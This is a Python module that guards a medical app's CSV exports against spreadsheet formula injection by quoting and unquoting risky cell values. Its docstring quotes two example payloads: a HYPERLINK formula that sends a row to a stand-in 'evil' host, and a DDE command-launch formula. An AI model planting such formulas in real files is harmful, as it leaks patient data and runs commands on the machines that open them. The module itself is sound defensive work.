"""
CSV injection defence for MedicalAI - Light Weight.

Every user-supplied value this app stores - patient names, allergies, medication
lists, clinic stock, free-text notes - ends up in a CSV that a clinic is
explicitly encouraged to open in a spreadsheet. That is the whole point of using
CSV: a nurse can read and correct their own data without special tooling.

It is also the vulnerability. Excel, LibreOffice and Google Sheets treat a cell
beginning with =, +, -, @, or a leading tab/carriage return as a FORMULA rather
than text. A medication field containing

    =HYPERLINK("http://evil/"&A1,"click")

exfiltrates the row when someone opens the file, and legacy Excel DDE payloads
(=cmd|'/c calc'!A1) can prompt to launch a process. The attacker does not need
access to the machine - they only need one field to reach the CSV, which for a
patient-facing tool means typing it into their own profile.

The defence is to prefix such values with a single quote on write, which
spreadsheets treat as "the rest of this cell is literal text". Because that
would otherwise corrupt the stored value, reads strip the guard back off, so a
value round-trips unchanged through the application while remaining inert in a
spreadsheet.

This is applied at the CSV boundary rather than at input time deliberately: the
data is not dangerous in Python, only in a spreadsheet, and mangling it on entry
would mean a drug legitimately named with a leading character could never be
stored correctly.
"""

# Characters that make a spreadsheet interpret a cell as a formula. The tab and
# carriage return matter because Excel strips leading whitespace before deciding,
# so "\t=1+1" is still evaluated.
DANGEROUS_PREFIXES = ("=", "+", "-", "@", "\t", "\r")

GUARD = "'"


def sanitize_cell(value):
    """Make one value inert in a spreadsheet, preserving it as text.

    Returns the value unchanged unless it would be read as a formula.
    """
    if value is None:
        return ""
    text = value if isinstance(value, str) else str(value)
    if text.startswith(DANGEROUS_PREFIXES):
        return GUARD + text
    return text


def desanitize_cell(value):
    """Reverse sanitize_cell, so stored values round-trip exactly.

    Only strips a leading quote when it actually guards a formula character - a
    value the user genuinely typed as "'hello" keeps its apostrophe.
    """
    if not isinstance(value, str) or not value.startswith(GUARD):
        return value
    rest = value[1:]
    return rest if rest.startswith(DANGEROUS_PREFIXES) else value


def sanitize_row(row):
    """Apply sanitize_cell across a dict of CSV values."""
    return {key: sanitize_cell(val) for key, val in row.items()}


def desanitize_row(row):
    """Apply desanitize_cell across a dict read back from CSV."""
    return {key: desanitize_cell(val) for key, val in row.items()}


def is_dangerous(value):
    """True if `value` would be evaluated as a formula by a spreadsheet."""
    return isinstance(value, str) and value.startswith(DANGEROUS_PREFIXES)
